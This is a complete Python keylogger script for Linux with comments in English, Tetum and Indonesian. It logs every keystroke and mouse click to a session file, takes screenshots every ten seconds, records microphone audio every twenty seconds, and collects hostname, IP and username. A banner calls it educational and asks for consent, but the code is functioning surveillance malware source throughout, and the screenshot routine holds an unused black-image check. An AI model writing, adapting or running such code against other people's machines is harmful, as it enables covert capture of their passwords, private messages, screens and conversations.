#!/usr/bin/env python3
"""
ADVANCED KEYLOGGER WITH SCREENSHOT & AUDIO
Working version for Kali Linux

KEYLOGGER AVANSADU HO SCREENSHOT & AUDIO
Versaun funsionamentu ba Kali Linux
"""

import os
import sys
import time
import threading
import platform
import socket
from datetime import datetime
from pynput import keyboard, mouse


# Import optional modules
# Importa módulu opsionál sira

try:
    import pyscreenshot
    SCREENSHOT_AVAILABLE = True
except ImportError:
    SCREENSHOT_AVAILABLE = False

try:
    import sounddevice as sd
    import wave
    AUDIO_AVAILABLE = True
except ImportError:
    AUDIO_AVAILABLE = False

class UltimateKeylogger:
    def __init__(self):
        self.log = ""
        self.screenshot_count = 0
        self.audio_count = 0
        self.is_running = True
        self.start_time = time.time()
        
        # Create output folder
        # Kria folder output
        self.output_dir = "keylogger_captures"
        if not os.path.exists(self.output_dir):
            os.makedirs(self.output_dir)

        # Session log file: every keystroke is written immediately (append+flush)
        # Arkivu log sesaun: kada teklabút hakerek hela ida-idan
        session_stamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        self.session_file = os.path.join(self.output_dir, f"keys_session_{session_stamp}.txt")
        with open(self.session_file, "a", encoding="utf-8") as f:
            f.write(f"Session start: {session_stamp}\n")
        
        # System info
        # Informasaun sistema
        self.system_info = self.get_system_info()
        
        print("\n" + "="*60)
        print("ULTIMATE KEYLOGGER v4.0")
        print("="*60)
        print(f"Hostname: {self.system_info['hostname']}")
        print(f"IP: {self.system_info['ip']}")
        print(f"OS: {self.system_info['system']}")
        print(f"User: {self.system_info['username']}")
        print(f"Screenshot: {'ENABLED' if SCREENSHOT_AVAILABLE else 'DISABLED'}")
        print(f"Audio: {'ENABLED' if AUDIO_AVAILABLE else 'DISABLED'}")
        print(f"Output: {os.path.abspath(self.output_dir)}")
        print("="*60)
    
    def get_system_info(self):
        return {
            "hostname": socket.gethostname(),
            "ip": socket.gethostbyname(socket.gethostname()),
            "platform": platform.platform(),
            "system": platform.system(),
            "username": os.getlogin() if hasattr(os, 'getlogin') else "Unknown",
        }
    
    def on_key_press(self, key):
        try:
            key_str = key.char
        except AttributeError:
            if key == keyboard.Key.space:
                key_str = " "
            elif key == keyboard.Key.enter:
                key_str = "\n"
            elif key == keyboard.Key.backspace:
                key_str = "[BS]"
            elif key == keyboard.Key.tab:
                key_str = "[TAB]"
            elif key == keyboard.Key.esc:
                key_str = "[ESC]"
            elif key == keyboard.Key.ctrl_l or key == keyboard.Key.ctrl_r:
                key_str = "[CTRL]"
            elif key == keyboard.Key.shift:
                key_str = "[SHIFT]"
            elif key == keyboard.Key.alt_l or key == keyboard.Key.alt_r:
                key_str = "[ALT]"
            else:
                key_str = f"[{key}]"
        
        self.log += key_str
        print(key_str, end='', flush=True)
        
        # Tulis langsung ke file sesi (append + flush) supaya tidak hilang
        # Hakerek diretu ba arkivu sesaun (append + flush) atu la lakon
        try:
            with open(self.session_file, "a", encoding="utf-8") as f:
                f.write(key_str)
        except Exception as e:
            print(f"[-] Erru hakerek log: {e}")
    
    def on_mouse_click(self, x, y, button, pressed):
        if pressed:
            click_log = f"\n[MOUSE] {button} at ({x}, {y})"
            self.log += click_log
            try:
                with open(self.session_file, "a", encoding="utf-8") as f:
                    f.write(click_log)
            except Exception:
                pass
    
    def take_screenshot(self):
        if not SCREENSHOT_AVAILABLE:
            return
        
        try:
            self.screenshot_count += 1
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            filename = os.path.join(self.output_dir, f"screen_{timestamp}.png")
            
            img = pyscreenshot.grab()
            img.save(filename)
            
            # Deteksi screenshot hitam (Wayland + GNOME Shell menutup API)
            # Deteksaun screenshot tomak (Wayland + GNOME Shell taka API)

        except Exception as e:
            print(f"[-] Screenshot error: {e}")
            return None

    @staticmethod
    def _is_black(img, threshold=4):
        """True jika gambar hampir seluruhnya hitam"""
        try:
            gray = img.convert("L")
            hist = gray.histogram()
            total = sum(hist)
            dark = sum(hist[:threshold])
            return dark / total > 0.99
        except Exception:
            return False
    
    def record_audio(self, duration=5):
        if not AUDIO_AVAILABLE:
            return
        
        try:
            self.audio_count += 1
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            filename = os.path.join(self.output_dir, f"audio_{timestamp}.wav")
            
            fs = 44100
            print(f"[*] Gravasaun {duration}s audiu...")
            
            recording = sd.rec(int(duration * fs), samplerate=fs, channels=2)
            sd.wait()
            
            with wave.open(filename, 'wb') as wav:
                wav.setnchannels(2)
                wav.setsampwidth(2)
                wav.setframerate(fs)
                wav.writeframes(recording.tobytes())
            
            print(f"[✓] Áudiu rai ona: {filename}")
            return filename
            
        except Exception as e:
            print(f"[-] Erru audiu: {e}")
            return None
    
    def background_tasks(self):
        """Handle periodic tasks in background"""
        last_screenshot = time.time()
        last_audio = time.time()
        
        while self.is_running:
            current = time.time()
            
            # Screenshot kada 10 segundo
            if current - last_screenshot >= 10:
                self.take_screenshot()
                last_screenshot = current
            
            # Audio kada 20 segundo
            if current - last_audio >= 20:
                self.record_audio(5)
                last_audio = current
            
            # Log sudah ditulis langsung ke file sesi setiap tombol,
            # jadi tidak perlu auto-save lagi di sini.
            # Log hakerek hela diretu ba arkivu sesaun kada teklabút.
            time.sleep(1)
    
    def run(self):
        print("\n[*] Hahú halao monitorizasaun...")
        print("[*] Hanehan Ctrl+C atu para\n")
        
        # Test capabilities
        print("[*] Kapasidade sira teste nian...")
        self.take_screenshot()
        self.record_audio(2)
        print("[*] Teste sira kompletu ona. Monitorizasaun ativu!\n")
        
        # Start background thread
        bg_thread = threading.Thread(target=self.background_tasks, daemon=True)
        bg_thread.start()
        
        # Start listeners
        with keyboard.Listener(on_press=self.on_key_press) as k_listener:
            with mouse.Listener(on_click=self.on_mouse_click) as m_listener:
                try:
                    # Main loop
                    while self.is_running:
                        time.sleep(1)
                except KeyboardInterrupt:
                    print("\n\n[!] Programa hapara husi utilizador...")
                    self.is_running = False
        
        # Log sudah tersimpan langsung per keystroke di session file
        # Log rai hela ona kada teklabút iha arkivu sesaun
        with open(self.session_file, "a", encoding="utf-8") as f:
            f.write(f"\nSession end: {datetime.now().strftime('%Y%m%d_%H%M%S')}\n")
        
        # Stats
        print("\n" + "="*50)
        print("SUMÁRIU SESAUN:")
        print("="*50)
        print(f"• Tempu hala'o: {time.time() - self.start_time:.1f}s")
        print(f"• Imajen sira: {self.screenshot_count}")
        print(f"• Gravasaun audio sira: {self.audio_count}")
        print(f"• Arkivu/Files sira ne'ebé rai iha: {os.path.abspath(self.output_dir)}")
        
        # List files
        print(f"\n• Log keyboard sesi ini: {self.session_file}")
        print(f"\n• Arkivu/Files sira ne'ebé kria ona:")
        files = os.listdir(self.output_dir)
        for file in sorted(files):
            size = os.path.getsize(os.path.join(self.output_dir, file))
            print(f"  - {file} ({size} bytes)")
        
        print("\n[✓] Keylogger para ho susesu!")
        print("="*50)

def main():
    os.system('clear')
    
    print("""
    ╔══════════════════════════════════════════════════════════════════╗
    ║   ⚠️  ATENSAUN IMPORTANTE TOOLS (LEI TETUN):                      ║
    ║                                                                  ║
    ║   Keylogger ne'e uza ba edukasaun ho aprendijaze!                ║
    ║   Uza de'it iha sistema ne'ebé ita-boot nian!                    ║
    ║   La bele uza ba:                                                ║
    ║     • Sistema sira seluk nian la ho lisensa                      ║
    ║     • Atividade ilegál sira                                      ║
    ║     • Violasaun privasidade                                      ║
    ║                                                                  ║
    ║   Creator: SH4DOWN1GHT                                           ║
    ╚══════════════════════════════════════════════════════════════════╝
    """)  # Asegura katak aspas triplu taka iha liña ida-ne'e
    
    print("\n" + "-"*50)  # Liña ida-ne'e tenke aliña ho imprime anteriór.

    
    
    consent = input("\nIta-boot komprende no konkorda? (sim/lae): ").strip().lower()
    
    if consent != 'sim':
        print("\n[✗] Operasaun kanseladu.")
        sys.exit(0)
    




    # Create and run keylogger
    # Kria no hala'o keylogger
    keylogger = UltimateKeylogger()
    keylogger.start_time = time.time()
    keylogger.run()

if __name__ == "__main__":
    # Dependants should be installed via: pip install -r requirements.txt
    # Módulu sira tenke instala ho: pip install -r requirements.txt
    missing = []
    if not SCREENSHOT_AVAILABLE:
        missing.append("pyscreenshot")
    if not AUDIO_AVAILABLE:
        missing.append("sounddevice")

    if missing:
        print(f"[!] Módulu falta: {', '.join(missing)}")
        print(f"    Instala ho: {sys.executable} -m pip install " + " ".join(missing))
    
    # Run main
    main()
